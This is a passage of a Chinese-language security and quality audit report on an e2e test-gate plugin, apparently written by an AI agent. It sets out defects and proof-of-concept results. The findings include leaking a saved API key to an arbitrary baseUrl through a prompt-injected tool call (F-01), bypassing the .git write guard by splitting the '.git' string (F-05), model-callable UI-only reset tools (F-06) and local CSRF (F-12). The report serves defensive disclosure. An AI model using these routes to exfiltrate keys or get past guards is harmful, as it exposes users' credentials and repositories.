# e2e-suite 全项目整体体检审查报告（v1.4.0 分支 + 未提交工作区）

- **审查日期**：2026-12-23
- **审查范围**：全项目整体体检。Git 分支 `release/v1.4.0`（本地 HEAD `d5fbf15 Release v1.4.0`，尚未推送远端），以及当前工作区 17 个未提交修改文件（`+1935 / -238`）。远端 `origin/main` 仍停留在 `v1.3.1`（`1bd2f4d`），远端无 `release/v1.4.0` 分支、无 `v1.4.0` 标签。
- **交付约束**：只出审查报告，未修改任何业务/测试代码。本文件为唯一新增的仓库内文件。
- **审查方式**：主代理直接精读核心代码（未转派子代理）；在系统临时目录自建隔离 Git 仓库做最小 PoC 实证（绝不触碰本仓库或真实密钥文件；模型外泄 PoC 使用自造假字符串密钥与本机临时监听端口闭环验证）。临时 PoC 文件已在审查后清理。

---

## 一、总体结论

**暂不建议合并或对外发布当前工作区状态。**

1. **存在多个已实证的假绿通道（P1）**：pytest 全 `xfailed` 用例会被判为 `pass / green` 并写入绿史；根目录非代码扩展名配置（如 `tsconfig.json`）改动在收工时直接走 `pass / clean-turn` 不跑测试（严格模式同样放行）。
2. **本次未提交改动新引入了凭据外泄链（P1 安全）**：`gate_model` 的 `test_connection` 支持传入任意 `draft.baseUrl`（含 `http://127.0.0.1:端口`），在不传 key 的情况下自动携带磁盘上已保存的 API Key 发向该地址，且不要求模型已启用。攻击者只需诱导模型调用一次工具即可把用户全局密钥外发。已在本地用假密钥闭环复现。
3. **默认模型数据权限与面板宣称的工具预算已失守**：
   - ChatGPT HTTP 模式下，标注 `_meta.ui.visibility: ['app']` 的 `project_reset` 和 `modules_manage` 可通过普通 `tools/call` 直接执行（已实测清掉基线、改配置成功）。
   - `E2E_SUITE_TOOLSET=daily` 精简目录不拦执行，不在 `tools/list` 里的工具照样能调用成功；桌面端精简模式还多出 3 个面板管理工具。
   - 桌面端默认 `tools/list` 实际下发 **29 个工具 / 16,447 字节**（CHANGELOG 和 Hindsight 承诺的是 22 个 / `<13.5 KiB`）。
4. **本地全量验证并非全绿**：
   - Node 全量 **322 / 323 通过、1 失败**（`tests/integration/adaptive.test.mjs:191`），耗时 560 秒；且 322 个 pass 中有 1 个是库文件 `e2e-suite/lib/test-safety.mjs` 被 Node 测试运行器误识别为测试文件空跑通过。
   - 本机环境下 `npm run test:panel` 直接报 `Cannot find module 'playwright'`；用临时 `NODE_PATH` 指到 Bun 缓存的 Playwright 并复用本机已下载 Chromium 补跑，出现 **Antigravity OK / ZCode OK / ChatGPT-Skybridge 失败（`'ZCode' !== 'ChatGPT'`）**。
   - **上述两处红灯同根因**：ZCode 会话 shell 自带 `ZCODE_PROJECT_DIR` / `CLAUDE_PROJECT_DIR`，测试子进程未清除；`host-compat.mjs` 的 `detectHost()` 把这两个环境变量的优先级放在 `clientName` 和 `chatgptMode` 之前。清除这两个变量后，`adaptive` 定向测试转绿，面板三端（Antigravity / ZCode / ChatGPT-Skybridge）**全部通过**。
   - `npm run test:pytest`：**41 / 41 全部通过**，0 跳过。
   - `node tools/bump.mjs --check`：8 处版本号一致（1.4.0），退出码 0。`git diff --check` 无空白错误。

---

## 二、验证执行记录（实测数字）

| 检查项 | 原始运行结果 | 说明与归因 |
|---|---|---|
| `node tools/bump.mjs --check` | 8/8 一致（1.4.0），exit 0 | 8 处清单/代码版本同步正常 |
| `node --test --test-concurrency=4` | **pass 322 / fail 1**（共 323），exit 1 | 唯一失败 `tests/integration/adaptive.test.mjs:191`；另 `e2e-suite/lib/test-safety.mjs` 被 Node 默认 glob 当成测试文件通过（`ok 1 - e2e-suite\lib\test-safety.mjs`） |
| 同 `adaptive` 失败项（清除 `ZCODE_PROJECT_DIR`/`CLAUDE_PROJECT_DIR`） | **1 / 1 通过** | 证实为宿主环境变量污染测试子进程 |
| `npm run test:pytest` | **41 / 41 通过，0 跳过**，exit 0 | 耗时约 121 秒（Node 24.3.0、pytest 9.1.1） |
| `npm run test:panel`（原生命令直接跑） | **未启动即失败**，`MODULE_NOT_FOUND: playwright` | 仓库零依赖，`playwright` 仅存在于 Bun 全局缓存，Node `require('playwright')` 找不到；CI 靠 `npm install --no-save` 安装 Playwright 1.64.1 |
| `tools/verify-panel.mjs`（临时 NODE_PATH + 本机 Chromium 1252，继承当前 shell 环境） | **Antigravity OK、ZCode OK、ChatGPT-Skybridge FAIL** | `verify-panel.mjs:603` 断言 `#hostName === 'ChatGPT'`，实际显示 `'ZCode'` |
| `tools/verify-panel.mjs`（清除 `ZCODE_PROJECT_DIR`/`CLAUDE_PROJECT_DIR`/`E2E_SUITE_HOST` 后） | **Antigravity OK、ZCode OK、ChatGPT-Skybridge OK** | 证实 Skybridge 失败与 `adaptive` 失败同源 |
| 隔离 CODEX_HOME 下 `codex plugin marketplace add` + `plugin add` + `mcp get` | 全部成功，`cwd` 解析为插件缓存根目录 | Codex `.codex-plugin/mcp.json` 的 `./mcp/server.mjs` 与 `cwd: "."` 在 Codex 语义下有效（此前疑虑排除） |

> 说明：本机默认 `node` 为 v24.3.0（执行 `node -e` 时）；部分子进程或脚本输出显示 v24.18.1（宿主 shell PATH 切换所致）。两种版本均 > 20.11。

---

## 三、分级缺陷发现

优先级定义：
- **P0**：普遍发布阻断或重大安全事故。
- **P1**：应尽快修复的严重功能/安全/假绿缺陷。
- **P2**：常规缺陷，应在下一版本修复。
- **P3**：低影响、文档/可维护性问题。

每条标注归属：**[未提交新增]** 表示本次工作区改动引入或显著放大；**[v1.4.0 存量]** 表示 HEAD `d5fbf15` 已存在。

---

### [P1] F-01 · 门禁假绿：`gate_model` 连接测试可将已保存 API Key 外发到任意 `baseUrl`（安全） · [未提交新增]

**位置**：`e2e-suite/lib/gate-model.mjs:688-747`（`testGateModelConnection`）、`e2e-suite/mcp/project.mjs:425-431`（透传 `draft`）

**问题**：
1. `testGateModelConnection` 在未配置 `apiKey` 且 `draft` 指定了 `baseUrl` 时，会用磁盘上已保存的全局/项目密钥补齐 `testKey`（第 732-733 行），把用户密钥发送到 `draft.baseUrl`。
2. 该接口不要求 `enabled === true`（第 747 行直接调 `sendModelRequest(..., purpose='connection')`，而 `reserveCall` 对 `purpose === 'connection'` 豁免 `cfg.enabled` 检查，见第 175 行）。也就是说，即使用户关闭了分析模型，模型仍可通过 MCP 工具调用它。
3. `project.mjs` 和 `project.html` 的 `gate_model` schema 对 `scope` 只声明了 `project | global`，但后端 `draft.baseUrl` 允许任意 URL（`http://127.0.0.1:<任意端口>` 被 `validateBaseUrl` 明确放行）。
4. 与 `docs/design/phase-7.md:25`「关闭分析模型工具包后……连接检查也不能向模型发起请求。只关闭自动模型配置时，仍可显式测试已保存的连接」的契约不符：现在连接测试不仅向未保存的新地址发请求，还会把旧地址的钥匙带过去。

**PoC 实测**（隔离临时目录，假密钥 `FAKE_AUDIT_KEY_...`）：
- 预先用 `configureGateModel` 在 `global` 保存密钥并设 `enabled: false`。
- 在本地启动一个临时 HTTP 监听端口模拟目标，然后调用 `testGateModelConnection(root, { draft: { scope:'global', provider:'openai-compatible', authMode:'api-key', baseUrl:'http://127.0.0.1:<port>/v1', model:'m1' } })`。
- 结果：返回 `{ ok: true }`，临时监听端口收到 1 次请求，`Authorization: Bearer <完整已保存密钥>`。

**影响**：被提示词注入或在上下文中被诱导的主模型，或任何能调用 MCP `gate_model` 的客户端，无需用户开启模型、无需提供密钥，即可把用户保存在本机全局配置中的 API Key 外发到攻击者服务器。

**修复建议**：
- 连接测试复用已保存密钥时，**强制使用密钥所属作用域已保存的 `baseUrl`**；若 `draft.baseUrl` 与已保存 `baseUrl` 不一致，要求必须同时显式提供新的 `apiKey`，绝不自动携带旧钥匙。
- 非本机回环或跨域重定向一律拒绝（保持 `redirect: 'error'`）。
- 如果用户未在面板显式发起测试，MCP 工具层面对 `test_connection` 也应校验服务端会话授权，而不是仅凭模型传入参数触发带密钥请求。

---

### [P1] F-02 · 门禁假绿：pytest 全部 `xfailed` 被判定为 `pass / green` 并写入绿史 · [v1.4.0 存量]

**位置**：`e2e-suite/lib/evidence.mjs:152-157, 234-240`；`e2e-suite/lib/gate-core.mjs:1072-1083, 1309-1335`

**问题**：
`checkEvidence` 解析 pytest 汇总行时，`total` 把所有 `passed|failed|skipped|xfailed|xpassed|errors` 相加，但 `skipped` 只加了 `(\d+) skipped`，**漏加了 `xfailed`（以及非严格 `xpassed` 的语义处理）**。随后第 235 行 `total === 0 || total <= skipped` 判定“零执行”。当测试文件中全部是 `xfailed`（预期失败，pytest 退出码为 0）时，`total = N > 0`、`skipped = 0`，检查通过并走到 `gate-core` 的全绿分支 `pass / green`，同时写入 `ever-green` 绿史。

**PoC 实测**：
2 个全部断言失败的 `@pytest.mark.xfail` 用例，运行结果：
`{ decision: 'pass', reason: 'green', testResult: 'passed', evidence: { total: 2, skipped: 0 }, everGreenWritten: true }`。
由于决策是 `pass` 而不是 `unevaluated`，即使开启 `profile: 'strict'` 或 `E2E_SUITE_BLOCK_FAKE_GREEN=1` 的假绿硬拦截（`FAKE_GREEN_REASONS` 不含 `green`）也无法拦截。

**影响**：零有效通过用例（全部预期失败）被当作“测试通过”放行，还会因写入 `ever-green` 改变后续基线判断逻辑。

**修复建议**：把 `xfailed` 计入未实际通过的数量（加入 `skipped` 或单独 `xfailed` 字段），当 `passed === 0`（即 `total <= skipped + xfailed`）且无真实通过用例时返回 `no-tests-executed`（`unevaluated`）。补充 `xfailed` 全占与部分 `xfailed` 的回归测试。

---

### [P1] F-03 · 门禁假绿：非 `CODE_EXT` 根级配置改动在收工/严格模式下直接 `clean-turn` 放行 · [v1.4.0 存量]

**位置**：`e2e-suite/lib/gate-core.mjs:92-97`（`CODE_EXT`/`MANIFEST`）、`:673-701`（`gitChanges` 过滤）、`:944`（`clean-turn`）

**问题**：
`gitChanges` 在第 700 行只保留 `isCodePath(f)` 为真的改动文件。而 `isCodePath` 只认少量目录前缀（`src/`、`lib/`、`tests/`、`test/`、`spec/`、`pkg/`、`cmd/`）和 `CODE_EXT` 扩展名。根目录下的 `tsconfig.json`、`.env`（不在扩展名内）、`vite.config.*` 若在根目录虽 `MANIFEST` 覆盖了一部分，但 `tsconfig.json`、`.babelrc`、`jest.config.*`（部分覆盖）等都不在 `CODE_EXT` 或 `MANIFEST` 中，也不在 `src/lib/tests` 目录下。这些文件被 `gitChanges` 丢弃后，`dirtyFiles` 为空；且 `pruneStaleMarker` 在无代码文件被标记时也不会阻止空 `dirtyFiles` → 第 944 行 `pass / clean-turn` 放行。

**PoC 实测**：
Node 测试读取根目录 `tsconfig.json` 并断言字段值。提交干净基线后只把 `tsconfig.json` 改成会触发测试失败的值：
- `runGate(root, {})`（balanced）：`{ decision: 'pass', reason: 'clean-turn', testResult: 'not-run' }`
- `runGate(root, { once: { profile: 'strict' } })`（strict）：`{ decision: 'pass', reason: 'clean-turn', testResult: 'not-run' }`
- 强制全量运行 `runGate(root, { force: true, full: true })`：测试确实失败。

**影响**：配置、构建脚本、JSON/YAML 配置、Makefile 周边文件改动造成测试失败时，Stop hook 认为“没改代码”直接放行，严格模式同样失效。这是门禁最基础的“改动面收集”漏洞。

**修复建议**：`gitChanges` 用于判断 `clean-turn` 的工作区改动集合应包含**所有** Git 变更文件（或至少排除纯文档/非代码白名单后的所有文件，而不是仅 `isCodePath` 白名单内的文件）。`isCodePath` 只应决定是否写 PostToolUse 脏标记，不能用于过滤 `git status` 的真实变更。补充根级 `tsconfig.json`/`.env`/`config.yaml` 修改触发测试失败的收工测试。

---

### [P1] F-04 · 保护基线不可用：普通 `describe`/`it` 嵌套测试无法 `prepare` 保护基线 · [v1.4.0 存量]

**位置**：`e2e-suite/lib/evidence.mjs:124`（`passedNames` 对 node-test 不做层级过滤）与 `e2e-suite/lib/gate-core.mjs:1180-1181`

**问题**：
`passedNames('node-test', out)` 用 `/^\s*(?:[✔✓]\s+|ok \d+ - )/` 抓所有通过行，包含 `describe` 父套件名和子 `it` 名；而 `gate-core` 的 `nodeFailures` 只抓失败行，父套件在有子用例失败时若父套件行未标记失败或行数不一致，`cases = [...passedNames, ...names]` 的去重数量会不等于 `evidence.total - evidence.skipped`。对全绿的 `describe + 2 个 it` 用例，TAP/spec 输出里 `passedNames` 同时包含 `'suite'` 和 `'a'`、`'b'` 共 3 项，而 `evidence.total`（`# tests 2`）只有 2，导致 `3 !== 2` 触发 `incomplete-case-evidence`。

**PoC 实测**：
仅含 `describe('suite', () => { it('a',...); it('b',...) })` 的干净 Node 项目执行 `runGate(root, { prepare: true })`：
`{ decision: 'unevaluated', reason: 'incomplete-case-evidence', evidence: { total: 2, skipped: 0 } }`。

**影响**：使用 Node 原生 `describe`/`it` 嵌套组织测试的项目（极常见）完全无法建立保护基线；同时 `README.md:55` 默认开启的 `autoBaseline` 对这些项目会每次后台建基线失败并进入冷却循环，L3 补测、L4 修复、L5 资产全部因无 `protectedProject` 而不可用。且失败后没有向用户给出“因嵌套用例统计不支持”的明确解释（只有“用例标识不完整或重复”）。

**修复建议**：保护基线的用例枚举改用 `node:test` 顶层测试（TAP 中仅 nesting=0，或专用 reporter 事件中的顶层叶子测试），不要把套件聚合行算作用例；统一 `evidence.total`、`passedNames` 和 `cases` 的计数口径。补充 `describe` 嵌套（含失败子用例、skip 子用例）的 `prepare` 回归测试。

---

### [P1] F-05 · `.git` 写入防护可被测试内子命令/孙进程绕过；静态检查误拦只读操作 · [v1.4.0 存量，未提交改动重写但未修复]

**位置**：
- `e2e-suite/lib/git-write-guard.cjs:95-109`（只 monkey-patch `fs` / `fs.promises`）
- `e2e-suite/lib/git_guard/sitecustomize.py:79-90`（只审计 `open` / `os.*`，不拦 `subprocess`）
- `e2e-suite/lib/node-evidence.cjs:10-11`（测试子进程内将 `NODE_OPTIONS` 重置为加守卫前的 `E2E_GATE_NODE_OPTIONS`）
- `e2e-suite/lib/test-safety.mjs:14-24, 368-447`（`UNSAFE_IO` 含 `statSync`/`stat`/`readdir` 等只读 API）及 `e2e-suite/lib/gate-core.mjs:994-1001`（`hazards` 直接 `block / unsafe-test-asset`）

**问题与 PoC 实证**：
1. **子命令绕过（实证）**：在受守卫的 Node 测试中 `spawnSync('git', ['tag', 'written-by-test'])`，`git` 是独立原生进程、不加载 JS `fs` hook，**`.git/refs/tags` 写入成功，门禁返回 `pass / green`**。Python 侧同理可用 `subprocess.run(['git', ...])`。
2. **孙进程绕过（实证）**：`node-evidence.cjs` 第 10-11 行在测试工作进程里把 `NODE_OPTIONS` 恢复为不含 `git-write-guard` 的原值。测试内再 `spawnSync(process.execPath, ['-e', "fs.writeFileSync('.git/...')"])` 的孙 Node 进程失去守卫——只要测试代码用 `['.g','it'].join('')` 避免字面量 `.git` 触发静态扫描，门禁即报 **`pass / green` 且 `.git/grandchild_marker` 已写入**。注意 `evidence.mjs:29` 把 `E2E_GATE_NODE_OPTIONS` 设为原始 `options`，`guardEnvironment` 注入的 `--require git-write-guard` 在 `node-evidence` 启动后的工作进程 `process.env.NODE_OPTIONS` 中被抹掉了（工作进程本身在 preload 时已加载守卫，但其后代不再加载）。
3. **只读误伤硬拦截（实证）**：测试文件里写 `fs.statSync('.git').isDirectory()` 或只读 `fs.readFileSync('.git/HEAD','utf8')`，会被 `inspectTests` 判为 `git-internal` 并返回 **`block / unsafe-test-asset`（不执行测试，决策 `block`）**。`unsafe-test-asset` 不在 `FAKE_GREEN_REASONS` 中，普通模式下就是硬 `exit 2` 拦截。合法读取 Git HEAD 或检查 `.git` 目录的测试会被一刀切拒绝。
4. **架构层面**：守卫本身注释（`git-write-guard.cjs:1`）承认“Defence against accidental mutations... not a sandbox”，但 `gate-core` 把它包装成了“测试写入防护”的卖点（`README.md:20` CHANGELOG：“Node 和 pytest 测试运行增加 Git 写入防护”），而阻断策略混用了“防误写”与“静态文本正则猜测”两种强度。
5. **审查现场实证（2026-12-23 本回合结束时真实发生）**：本机 ZCode 宿主实际挂载的 Stop 门禁是插件缓存中的 **1.3.3 旧版**（`~/.zcode/cli/plugins/cache/e2e-suite/e2e-suite/1.3.3/lib/test-safety.mjs`，仍是 `.git` 粗正则 + 文本含 `fs`/`Path` 即判违规）。本报告回合结束时该宿主 Stop hook 立即以 `unsafe-test-asset`（exit 2）拦截收工，点名的 `hazards` 为 `tests/harness/project.mjs`、`tests/integration/console.test.mjs`、`tests/integration/phase-7-1.test.mjs` 三个本仓完全合法的测试文件——它们只是包含临时夹具 `git init`、`.git/config` 忽略目录夹具字符串、以及测试 `inspectTests` 负例的嵌套字符串。而在当前工作区重写后的 `test-safety.mjs` 下 `inspectTests` 返回 `[]`。这直接证明了：**只要宿主加载的是旧版粗正则静态检查，本仓库自身的 Stop 收工就会被硬拦截、连测试都跑不起来**（同样解释了门禁日志中同日多次出现的 `frozen-test` 拦截，原因均为仓库预先存在的未提交测试改动）。

**修复建议**：
- 明确产品定位：如果目标是防止测试意外破坏仓库，运行期守卫不应依赖可被绕过的文本静态检查做硬 `block`（尤其不能把 `statSync`/`readFileSync` 这类只读操作判 `block`）。
- `node-evidence.cjs` 不要把 `NODE_OPTIONS` 重置到剥离守卫的版本（只剥离自身的 `probe` 与 trace 环境变量，保留 `guard` 的 `--require`），确保孙进程仍有文件写保护。
- 若要防测试执行 `git` 写命令，可在测试环境把 PATH 前置一个包装脚本拦截非只读 `git` 子命令，或在隔离临时 worktree 中运行测试（像 `auto-baseline` 的 clone 方案一样），这比 monkey-patch `fs` 可靠得多。

---

### [P1] F-06 · MCP 运行时权限边界失守：`_meta.ui.visibility` 只是“隐藏”，不是“禁止调用” · [v1.4.0 存量]

**位置**：
- `e2e-suite/mcp/runtime.mjs:298-300`（`project_reset` 仅检查 `canUseAppUi()`）、`:314-323`（`callTool` 对所有 `projectAppTools` 放行）
- `e2e-suite/mcp/runtime.mjs:447-478`（`tools/list` 与 `tools/call` 过滤逻辑不一致）
- `e2e-suite/lib/host-compat.mjs:39-40`（`mcpAppsUi` 在 `chatgptMode` 或 `chatgpt-apps` 时无条件为 true）
- `e2e-suite/mcp/runtime.mjs:116, 450`（`E2E_SUITE_TOOLSET === 'daily'` 只过滤 `tools/list`，不过滤 `callTool`）

**PoC 实测**：
1. **ChatGPT HTTP 模式**：在 `chatgptMode: true, surface: 'mcp-http', strictRoots: true` 下调用 `tools/list` 可见 `modules_manage` 与 `project_reset`（被 `decorateToolForChatGpt(t, true)` 打上 `openai/visibility: 'private'` 后依然下发给客户端/模型）。直接通过 `tools/call` 调用：
   - `project_reset` 返回 `isError: false`，成功重置保护基线、绿史与脏标记。
   - `modules_manage` (`set_goals`) 返回 `isError: false`，成功修改项目配置。
2. **`E2E_SUITE_TOOLSET=daily` 精简目录**：普通非 UI 客户端的 `tools/list` 只有 7 个工具，但通过 `tools/call` 调用列表外的 `runs_list` 返回 `isError: false`，调用 `modules_manage` 返回 `isError: false`（可成功写入 `designGoals`）。精简目录只是“少展示”，没有执行拦截。
3. **默认 `tools/list` 工具数与体积超预算**：ZCode 桌面环境下 `tools/list` 实际返回 **29 个工具，序列化 16,447 字节**（26 个基础 `TOOLS` + 3 个 `projectAppTools`），而 CHANGELOG/历史验收记录宣称“保持 `projectTools` 为 22 个且 `< 13.5 KiB`”。`tests/unit/release-package.test.mjs` 只测了清单文件存在与路径，没有任何测试锁 `tools/list` 的总数量和总字节数（仅个别集成测试测了 daily 模式）。
4. **`project_reset` 在桌面端对模型同样可见可调用**：只要 `canUseAppUi()` 为 true（ZCode 桌面默认即 true），`project_reset` 就出现在发给模型的 `tools/list` 里且可执行，没有区分调用方是“UI 面板”还是“主模型”，用户仍可能被模型绕过面板确认弹窗重置基线（文档 `docs/design/configuration.md` / CHANGELOG 声称已收敛）。

**修复建议**：
- 若 `project_reset` 等工具要求仅面板可调用，应在 MCP 请求层区分 `_meta` / 调用来源或要求一次性 UI 令牌（例如面板加载时下发短期 token），不能靠 `_meta.ui.visibility` 和 `canUseAppUi()`。
- `callTool` 入口应与 `tools/list` 共用同一个 `visibleCatalog` 过滤器（包含 `E2E_SUITE_TOOLSET`、`pack` 与 UI-only 规则）。
- 增加对默认 `tools/list` 总工具数和序列化字节数的硬断言测试，避免 `TOOLS`（26 个）和文档宣称的“22 个 `<13.5 KiB`”持续漂移。

---

### [P1] F-07 · 本地全量测试红、面板 Skybridge 测试红：宿主环境变量污染测试隔离与 `detectHost` 误判 · [v1.4.0 存量，当前未提交工作区直接受影响]

**位置**：
- `tests/integration/adaptive.test.mjs:183-187`（`spawnSync` 直接传 `{...process.env, E2E_SUITE_TOOLSET: mode}`）
- `tools/verify-panel.mjs:538-541`（`checkChatGptSkybridge` 的 `env` 直接 `{...process.env, ...}`，未清除 `ZCODE_PROJECT_DIR`/`CLAUDE_PROJECT_DIR`；对比同文件第 45 行 `check()` 是清除过的）
- `e2e-suite/lib/host-compat.mjs:14-20`（`detectHost` 优先看 `E2E_SUITE_HOST` → `ZCODE_PROJECT_DIR` → Antigravity → `ZCODE` clientName → `CLAUDE_PROJECT_DIR` → `CODEX` → 最后才是 `chatgptMode`/`chatgpt-apps`）

**问题**：
在 ZCode Desktop 会话终端里跑 `npm test` / `npm run test:panel` 时，shell 自动带有 `ZCODE_PROJECT_DIR` 与 `CLAUDE_PROJECT_DIR` 环境变量。子进程继承后，`detectHost` 第 15 行先命中 `ZCODE_PROJECT_DIR`，即使 `clientInfo.name` 是 `'ChatGPT'`、`chatgptMode` 是 `true`，`host` 也被判为 `'zcode-desktop'`。导致：
1. `adaptive.test.mjs` 里 `canUseAppUi()` 变成 true，`tools/list` 多出 `modules_manage`/`project_reset`/`qa_assist` 三项而断言失败（CI 里没有 `ZCODE_PROJECT_DIR` 所以 CI 绿、本机红）。
2. `verify-panel.mjs` 的 ChatGPT-Skybridge 用例首屏 `#hostName` 显示 `'ZCode'` 而非 `'ChatGPT'`，导致 `npm run test:panel` 在本机 ZCode 会话里必失败（Antigravity 和 ZCode 两关通过）。
3. 真实场景同理：如果用户在 ZCode 终端里手动启动 `npm run mcp:chatgpt`（ChatGPT HTTP 桥接服务），继承的 `ZCODE_PROJECT_DIR` 会让 ChatGPT 面板识别成 ZCode、甚至使用 ZCode 的工作区绑定路径。

**PoC 实测**：清除 `ZCODE_PROJECT_DIR`/`CLAUDE_PROJECT_DIR`/`E2E_SUITE_HOST` 后，上述 `adaptive` 用例与面板三端测试全部通过。

**修复建议**：
1. `detectHost` 中显式意图优先级应高于环境变量：先认 `opts.chatgptMode` / `E2E_SUITE_HOST === 'chatgpt*'` / `clientName` 显式声明，再回退到 `ZCODE_PROJECT_DIR` 等环境变量。
2. 测试基架（`tests/harness/project.mjs` 统一处理，以及 `verify-panel.mjs` 的 `checkChatGptSkybridge`）默认从子进程 env 中删除 `ZCODE_PROJECT_DIR`、`CLAUDE_PROJECT_DIR`、`CODEX_CI`、`E2E_SUITE_HOST` 等宿主残留变量（测试自身需要时再显式注入）。

---

### [P1] F-08 · 自动基线/后台复验与重置、切换并发缺乏生命周期互斥：重置后基线“复活” · [v1.4.0 存量]

**位置**：
- `e2e-suite/lib/auto-baseline.mjs:186-196`（隔离副本跑完直接 `publishProtection`）及 `:305-320`（detached 子进程启动）
- `e2e-suite/lib/project-store.mjs:294-296`（`publish` 对 `protection.json` 冲突返回通用错误）与 `e2e-suite/lib/gate-core.mjs:1455-1463`（`reset()` 删除 `auto-baseline.json` 文件但**不杀正在跑的 detached runner 进程**）
- `e2e-suite/mcp/project.mjs:186-220, 215-219`（`terminateBackground()` 遍历 `bgWorkers` 终止 Worker，但模块级 `bgWorkers` 在所有 `createProjectService` 实例之间共享；Worker 里跑的是 `spawnSync` 测试子进程，直接 `w.terminate()` 强杀 Worker 不会清理其 `spawnSync` 派生出来的测试孙进程树）
- `e2e-suite/mcp/runtime.mjs:208-243`（`runInToolWorker` 主线程 `activeWorkers` 只管理完成态引用；Worker 内执行 `service.call` 绕过主线程服务实例的状态与并发约束）

**PoC 实测**：
1. 在脏工作区启动 `prepareBaselineFromHead`（隔离克隆跑慢测试约 2.5 秒），900ms 时调用 `reset(root)`（清基线/重置状态），随后子进程跑完并调用 `publishProtection`：结果 `reset` 当下基线已清（`protRightAfterReset: false`），但子进程结束后 **`protAfterChildFinished: true`，基线复活**。同时旧 detached 进程的 `autoBaseline` 状态写入也可能与新启动的任务互相覆盖。
2. `project_resume` 用模块级 `bgWorkers` 保存 Worker，但 `background` Map 是模块级共享、而每个 Worker（`tool-worker.mjs`）内部又新建一个独立的 `createProjectService`（见 `tool-worker.mjs:13`）：在主线程发起的长工具任务如果内部触发 `resume`，它的 `background` Map 在主线程是看不到的。

**修复建议**：
- `auto-baseline` 任务绑定启动时的 `head` + 代次/generation token，发布前比对当前项目是否执行过 `reset`（可用 epoch 文件或递增 revision 标记）；`reset` 应终止对应 `pid` 的子进程树或写入取消标记，runner 在发布前检查取消标记。
- 统一 Worker 生命周期管理，禁止用模块级共享 Map 混合主线程与工具 Worker 的后台任务状态。

---

### [P2] F-09 · 幽灵脏标记误拒干净工作区，阻断保护基线建立 · [v1.4.0 存量]

**位置**：`e2e-suite/lib/gate-core.mjs:711-738`（`pruneStaleMarker`）、`:759-767`（`cleanRevision`）

**问题**：`pruneStaleMarker` 只有在 HEAD 发生变化时才检查工作区是否干净并删除 marker。如果用户在编辑后 `git checkout -- file` / `git restore` / `git stash` 把工作区恢复干净（HEAD 未变），`markerPath` 依然存在，导致 `cleanRevision`（第 761 行 `if (fs.existsSync(st.markerPath)) return null`）永远返回 null，`baseline_prepare` 和 `runGate({ prepare: true })` 返回 `unevaluated / clean-revision-required`，提示“需要干净的 Git 提交”——但 `git status` 实际是干净的。同样也会让无 force 的 Stop 检查多跑测试（虽然这不算假绿，但会误拒建基线）。

**PoC 实测**：`markEdit` 后改文件再 `git checkout --` 恢复，`git status` 干净，但 `markerStillExists: true`，`prepare` 返回 `clean-revision-required`。

**修复建议**：`pruneStaleMarker`（或 `cleanRevision`）只要发现 `git status --porcelain` 为空，就应清除脏标记（脏标记的目的是追踪未提交改动，工作树已干净说明标记内容已无意义）。

---

### [P2] F-10 · `gate_model` 密钥预览边界错误与旧配额文件重复计数 · [v1.4.0 存量]

**位置**：
- `e2e-suite/lib/gate-model.mjs:68-72`（`maskKey`）、`:425-431`（`secrets` 返回 `apiKeyPreview` 且通过 `gate_model get` 暴露给模型）
- `e2e-suite/lib/gate-model.mjs:162-172`（`readUsage` 把 legacy `gate-model-usage.json` 的 `count` 与 `model-calls/<day>/` 下的 slots 文件数直接相加）

**PoC 实测**：
1. 7 位密钥 `ABCDEF7` 的预览为 `ABC***DEF7`，`replace('***','')` 后恰好等于完整密钥 `ABCDEF7`（`projectPreviewRevealsFullKey: true`）。而 `apiKeyPreview` 在 `gateModelConfig()` 里默认返回给调用方，且 `project_overview` 完整视图也内嵌 `gateModel` 字段。文档说“密钥独立存 `0o600` 文件永不回显”，对 7-10 位密钥这条承诺不成立。
2. 磁盘遗留 `gate-model-usage.json` 记录 `{count: 15}` 且当日已有若干 slots 时，`count` 与 slots 数相加造成重复计数：实测 `maxCallsPerDay = 20` 时，**只实际发出了 4 次 HTTP 请求就报 `daily-budget-exceeded`**（第 5 次即被拒），`callsToday` 直接显示 20。

**修复建议**：
- `maskKey` 最短只显示首尾各 2 位（或固定返回 `***` / `已配置`，预览仅在明确校验过长度后给，且永远不要对短于 12 位的 key 同时暴露首尾）。
- `readUsage` 若当日已存在 `model-calls/<day>` 目录（slots 机制启用），以 slots 为准（仅做 `max(base, slots.length)` 迁移或一次性迁移 legacy count 后删除旧文件），不要每次累加。

---

### [P2] F-11 · 工具 Worker 卸载绕过主线程缓存与并发互斥，`stdio` 服务无请求超时与背压 · [v1.4.0 存量]

**位置**：`e2e-suite/mcp/tool-worker.mjs:13-15` 与 `e2e-suite/mcp/runtime.mjs:208-243, 315-331`

**问题**：
- 主线程的 `callTool` 只先检查了 `pack`（`isToolEnabled`）与 `project_reset` 可用性，随后在 Worker 中新建独立的 `createProjectService`，使用主线程传来的 `project` 对象快照执行 `bindExact([project])` 和 `service.call(name, args)`。
- 主线程进程内的缓存（`delivery.mjs` 的 `trees`、`task-assets.mjs` 的 `cache`）在 Worker 内完全独立（Worker 只算自己的缓存），完成后主线程 `clearDeliveryCache()/clearAssetCache()`，但主线程与 Worker **同时对同一个项目根目录运行测试/改文件没有互斥锁**（例如主线程在跑 `project_resume` 后台 Worker，同时前台 `project_run` 又起一个 Worker 跑测试；或两个 `tools/call` 并发请求同一 `project_run` 会同时启动两个 `node --test` 子进程争抢资源、互相修改 gate-state 标记）。
- `server.mjs:30-53` 对 stdin 行 JSON 解析失败后直接 `continue`（不返回 JSON-RPC parse error）；且同一连接的多个 `tools/call` 不做顺序或并发上限控制，模型一口气发 20 个 `test_gate_run` 就会同时启动 20 个测试 Worker。

**修复建议**：
- 在 `runInToolWorker` 按 `root` 加进程内互斥队列（同项目串行执行变更/运行类工具，不同项目可并行）。
- Worker 执行前重新在主线程校验绑定是否仍有效（当前 `bindExact` 信任了主线程传入的旧 `binding` UUID，即使 roots 已换，Worker 仍可能执行已过期项目）。

---

### [P2] F-12 · HTTP Streamable 服务在默认无 token 下允许任意本地网页跨域执行写工具与跑测试（本地 CSRF） · [v1.4.0 存量]

**位置**：`e2e-suite/mcp/http-server.mjs:17-24`（`DEFAULT_ALLOWED_ORIGINS` 含 `http://localhost:*`、`http://127.0.0.1:*`）、`:110-113`（`isOriginAllowed` 对无 Origin 直接返回 true）、`:124-126`（无 token 时不鉴权）

**PoC 实测**：
不传 `--token` 启动（文档/CLI 默认值），模拟本机任意 `http://localhost:5173` 来源网页：
- CORS 预检 `OPTIONS` 返回 204 且 `Access-Control-Allow-Origin: http://localhost:5173`。
